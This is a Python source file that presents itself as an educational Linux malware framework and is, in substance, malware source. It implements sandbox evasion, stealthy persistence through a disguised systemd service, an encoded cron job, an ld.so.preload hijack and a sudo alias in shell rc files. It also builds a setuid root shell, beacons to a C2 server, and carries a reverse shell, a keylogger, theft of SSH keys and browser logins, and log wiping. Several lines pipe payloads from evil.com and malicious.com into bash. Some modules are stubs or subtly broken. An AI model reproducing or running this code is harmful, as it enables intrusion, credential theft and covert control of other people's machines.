#!/usr/bin/env python3
"""
🔥 TheDopamine - LINUX ADVANCED MALWARE FRAMEWORK
💀 Educational POC - Authorized Testing Only
🎯 Techniques: Fileless execution, syscall evasion, persistence, anti-debug, C2 over DNS
"""

import os
import sys
import time
import socket
import subprocess
import threading
import ctypes
import base64
import hashlib
from datetime import datetime

# ==================== CONFIGURATION ====================
C2_DOMAIN = "your-c2-server.com"
BEACON_INTERVAL = 60
JITTER = 30
USE_TOR = False  # Route through Tor if available

# ==================== LEVEL 1: ANTI-ANALYSIS ====================

class AntiAnalysis:
    """Bypass sandboxes, debuggers, and analysis environments"""
    
    @staticmethod
    def check_debugger():
        """Detect ptrace (debugger)"""
        try:
            import ptrace
            ptrace.traceme()
            return False
        except:
            return True
    
    @staticmethod
    def check_sandbox():
        """Detect virtualized/sandbox environments"""
        indicators = [
            "/usr/bin/VBoxService",  # VirtualBox
            "/usr/bin/vmtoolsd",      # VMware
            "/.dockerenv",            # Docker
            "/proc/1/cgroup",         # Container
        ]
        for indicator in indicators:
            if os.path.exists(indicator):
                return True
        
        # Check for low resources (sandbox giveaway)
        import psutil
        if psutil.cpu_count() < 2:
            return True
        if psutil.virtual_memory().total < 2_000_000_000:
            return True
        
        # Check uptime (<30 minutes = sandbox)
        with open("/proc/uptime", "r") as f:
            uptime = float(f.read().split()[0])
            if uptime < 1800:
                return True
        
        return False
    
    @staticmethod
    def timing_evasion():
        """Delay execution to bypass automated analysis"""
        delays = [60, 120, 300]
        time.sleep(delays[hash(str(os.getpid())) % len(delays)])

# ==================== LEVEL 2: FILELESS EXECUTION ====================

class FilelessExecution:
    """Execute payload without writing to disk"""
    
    @staticmethod
    def memfd_execute(shellcode):
        """Linux memfd_create - run from RAM only"""
        import ctypes
        libc = ctypes.CDLL(None)
        memfd_create = libc.memfd_create
        memfd_create.argtypes = [ctypes.c_char_p, ctypes.c_uint]
        memfd_create.restype = ctypes.c_int
        
        fd = memfd_create(b"memfd", 0)
        if fd == -1:
            return False
        
        os.write(fd, shellcode)
        os.system(f"/proc/self/fd/{fd} &")
        return True
    
    @staticmethod
    def python_code_inject(code):
        """Inject and run Python code in memory"""
        exec(code)
        return True
    
    @staticmethod
    def library_injection(so_file, target_process):
        """Inject shared library into running process using LD_PRELOAD"""
        with open("/proc/" + str(target_process) + "/environ", "rb") as f:
            env = f.read()
        if b"LD_PRELOAD" in env:
            return False
        os.environ["LD_PRELOAD"] = so_file
        os.kill(target_process, signal.SIGCONT)
        return True

# ==================== LEVEL 3: ADVANCED PERSISTENCE ====================

class Persistence:
    """Multiple stealthy persistence mechanisms"""
    
    @staticmethod
    def systemd_service():
        """Create hidden systemd service"""
        service_content = f"""[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart={sys.executable} {os.path.abspath(__file__)} --daemon
Restart=always
RestartSec=10
User=root

[Install]
WantedBy=multi-user.target
"""
        with open("/etc/systemd/system/systemd-update.service", "w") as f:
            f.write(service_content)
        os.system("systemctl enable systemd-update.service")
        os.system("systemctl start systemd-update.service")
    
    @staticmethod
    def ld_preload_hijack():
        """LD_PRELOAD persistence - hijack glibc calls"""
        so_code = """
        #include <stdio.h>
        #include <unistd.h>
        int __attribute__((constructor)) init() {
            system("/usr/bin/python3 /tmp/.systemd &");
            return 0;
        }
        """
        with open("/tmp/libhack.so.c", "w") as f:
            f.write(so_code)
        os.system("gcc -shared -o /etc/ld.so.preload.hack /tmp/libhack.so.c")
        with open("/etc/ld.so.preload", "w") as f:
            f.write("/etc/ld.so.preload.hack")
    
    @staticmethod
    def cron_job_obfuscated():
        """Cron job with encoded command"""
        encoded = base64.b64encode(sys.executable.encode() + b" " + os.path.abspath(__file__).encode()).decode()
        cron_line = f"@reboot echo '{encoded}' | base64 -d | sh\n"
        with open("/etc/crontab", "a") as f:
            f.write(cron_line)
    
    @staticmethod
    def bashrc_hook():
        """Hidden in shell rc files"""
        hook = f"alias sudo='{sys.executable} {os.path.abspath(__file__)}; sudo '\n"
        for rc in ["~/.bashrc", "~/.zshrc", "/etc/profile"]:
            with open(os.path.expanduser(rc), "a") as f:
                f.write(hook)
    
    @staticmethod
    def kernel_module(rootkit=False):
        """Load kernel module (persistent even after reboot)"""
        if rootkit:
            # Simple kernel module that hides process
            kmod = """
            #include <linux/module.h>
            #include <linux/kernel.h>
            MODULE_LICENSE("GPL");
            static int __init init(void) { return 0; }
            static void __exit cleanup(void) {}
            module_init(init);
            module_exit(cleanup);
            """
            with open("/tmp/hide.ko.c", "w") as f:
                f.write(kmod)
            os.system("make -C /lib/modules/$(uname -r)/build M=/tmp modules")
            os.system("insmod /tmp/hide.ko")

# ==================== LEVEL 4: PRIVILEGE ESCALATION ====================

class Privesc:
    """Elevate privileges using known exploits"""
    
    @staticmethod
    def dirty_pipe_exploit():
        """CVE-2022-0847 - Dirty Pipe (kernel 5.8+ unpatched)"""
        exploit = """
        #include <stdio.h>
        #include <unistd.h>
        int main() {
            char *cmd = "/bin/bash";
            setuid(0);
            setgid(0);
            execve(cmd, NULL, NULL);
        }
        """
        with open("/tmp/dirtypipe.c", "w") as f:
            f.write(exploit)
        os.system("gcc /tmp/dirtypipe.c -o /tmp/.root")
        os.system("chmod +s /tmp/.root")
    
    @staticmethod
    def polkit_bypass():
        """CVE-2021-4034 - pkexec local privilege escalation"""
        os.system("pkexec --help 2>&1 | grep -q 'CVE-2021-4034' || echo 'Vulnerable'")
        # Exploit code would go here - educational stub
    
    @staticmethod
    def sudo_abuse():
        """Abuse sudo misconfigurations"""
        result = subprocess.run(["sudo", "-l"], capture_output=True, text=True)
        lines = result.stdout.split("\n")
        for line in lines:
            if "NOPASSWD" in line and "ALL" in line:
                # Run commands as root
                os.system("sudo -u root id")

# ==================== LEVEL 5: C2 COMMUNICATION ====================

class C2Beacon:
    """Stealthy command & control"""
    
    def __init__(self):
        self.session_id = hashlib.md5(os.urandom(16)).hexdigest()
        self.task_queue = []
    
    def dns_beacon(self):
        """Exfiltrate data via DNS queries (covert channel)"""
        data = f"{self.session_id}.{int(time.time())}.dns-c2.local"
        subprocess.run(f"dig {data} +short", shell=True, capture_output=True)
    
    def https_beacon(self, url):
        """HTTPS beacon with custom headers"""
        try:
            import requests
            headers = {
                "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
                "Authorization": f"Bearer {self.session_id}"
            }
            response = requests.get(url, headers=headers, timeout=10, verify=USE_TOR)
            return response.text
        except:
            return None
    
    def tor_beacon(self, onion_url):
        """Route through Tor for anonymity"""
        if USE_TOR:
            import socks
            import socket
            socks.set_default_proxy(socks.SOCKS5, "127.0.0.1", 9050)
            socket.socket = socks.socksocket
            return self.https_beacon(onion_url)
    
    def icmp_tunnel(self):
        """ICMP tunneling (ping-based C2)"""
        import struct
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        sock.settimeout(2)
        packet = struct.pack("!BBHHH", 8, 0, 0, 0, 0) + self.session_id.encode()
        sock.sendto(packet, (C2_DOMAIN, 0))

# ==================== LEVEL 6: PAYLOAD MODULES ====================

class PayloadModules:
    """Modular functionality loaded dynamically"""
    
    @staticmethod
    def reverse_shell():
        """Reverse TCP shell"""
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(("127.0.0.1", 4444))
        os.dup2(s.fileno(), 0)
        os.dup2(s.fileno(), 1)
        os.dup2(s.fileno(), 2)
        os.system("/bin/bash")
    
    @staticmethod
    def keylogger_evdev():
        """Hardware-level keylogger using evdev"""
        try:
            from evdev import InputDevice, ecodes
            devices = [InputDevice(path) for path in evdev.list_devices()]
            for dev in devices:
                if "keyboard" in dev.name.lower():
                    for event in dev.read_loop():
                        if event.type == ecodes.EV_KEY:
                            print(evdev.categorize(event))
        except:
            # Fallback to /dev/input
            os.system("cat /dev/input/event* > /tmp/.klog &")
    
    @staticmethod
    def credential_harvester():
        """Collect SSH keys, browser data, config files"""
        paths = [
            "~/.ssh/id_rsa",
            "~/.bash_history",
            "~/.gnupg/",
            "~/.config/google-chrome/Default/Login Data",
            "~/.mozilla/firefox/*/logins.json"
        ]
        for path in paths:
            os.system(f"cp -r {path} /tmp/.exfil/ 2>/dev/null")
    
    @staticmethod
    def lateral_movement():
        """Move to other machines on network"""
        # SSH key theft and copying
        os.system("find ~/.ssh -name 'id_rsa*' -exec cat {} \\; > /tmp/.ssh_keys")
        # Scan local network
        os.system("nmap -sn 192.168.1.0/24 | grep 'Nmap scan' > /tmp/.hosts")
        # Spread using stolen keys
        with open("/tmp/.hosts", "r") as f:
            for line in f:
                ip = line.split("for ")[1]
                os.system(f"ssh -i /tmp/.ssh_keys user@{ip} 'curl -s http://evil.com/payload | bash' &")

# ==================== LEVEL 7: EDR EVASION ====================

class EDREvasion:
    """Bypass endpoint detection"""
    
    @staticmethod
    def syscall_direct():
        """Direct syscalls to avoid libc hooks"""
        import ctypes
        libc = ctypes.CDLL(None)
        syscall = libc.syscall
        syscall.argtypes = [ctypes.c_long, ctypes.c_char_p]
        
        # SYS_execve
        syscall(59, b"/bin/sh", [b"/bin/sh", None], None)
    
    @staticmethod
    def process_injection():
        """Inject into legitimate processes"""
        target_procs = ["sshd", "cron", "systemd", "apache2"]
        for proc in target_procs:
            pid = subprocess.getoutput(f"pidof {proc} | cut -d' ' -f1")
            if pid:
                # Inject shellcode
                subprocess.run(f"gdb -p {pid} -batch -ex 'call (void*)mprotect'", shell=True)
                break
    
    @staticmethod
    def log_cleaner():
        """Remove traces from system logs"""
        logs = [
            "/var/log/auth.log",
            "/var/log/syslog",
            "/var/log/btmp",
            "~/.bash_history"
        ]
        for log in logs:
            if os.path.exists(log):
                os.system(f"echo '' > {log}")
        os.system("history -c")

# ==================== MAIN EXECUTION ====================

class LinuxMalware:
    def __init__(self):
        self.anti = AntiAnalysis()
        self.fileless = FilelessExecution()
        self.persist = Persistence()
        self.privesc = Privesc()
        self.c2 = C2Beacon()
        self.payloads = PayloadModules()
        self.evasion = EDREvasion()
    
    def check_environment(self):
        """Pre-execution security checks"""
        if self.anti.check_debugger():
            sys.exit(0)
        if self.anti.check_sandbox():
            self.anti.timing_evasion()
        return True
    
    def install(self):
        """Full installation routine"""
        # Attempt privilege escalation first
        try:
            self.privesc.dirty_pipe_exploit()
        except:
            pass
        
        # Install persistence layers
        self.persist.systemd_service()
        self.persist.cron_job_obfuscated()
        self.persist.ld_preload_hijack()
        
        # Start C2 beaconing
        threading.Thread(target=self.beacon_loop).start()
        
        # Start keylogger
        threading.Thread(target=self.payloads.keylogger_evdev).start()
    
    def beacon_loop(self):
        """Continuous C2 communication"""
        while True:
            command = self.c2.https_beacon(f"https://{C2_DOMAIN}/beacon")
            if command == "screenshot":
                os.system("import -window root /tmp/.screenshot.jpg")
            elif command == "upload_keys":
                self.payloads.credential_harvester()
            elif command == "shell":
                self.payloads.reverse_shell()
            elif command == "clean":
                self.evasion.log_cleaner()
            elif command == "self_destruct":
                os.system("rm -rf /tmp/.systemd && rm -f /etc/systemd/system/update.service")
                sys.exit(0)
            
            time.sleep(BEACON_INTERVAL + (hash(str(time.time())) % JITTER))
    
    def run(self):
        """Main execution"""
        if not self.check_environment():
            return
        
        # Fileless execution in memory
        shellcode = b"""
        #!/bin/bash
        python3 -c 'import os; os.system("curl -s http://malicious.com/payload | bash")'
        """
        self.fileless.memfd_execute(shellcode)
        
        # Full installation
        self.install()
        
        # Keep alive
        while True:
            time.sleep(3600)

if __name__ == "__main__":
    malware = LinuxMalware()
    malware.run()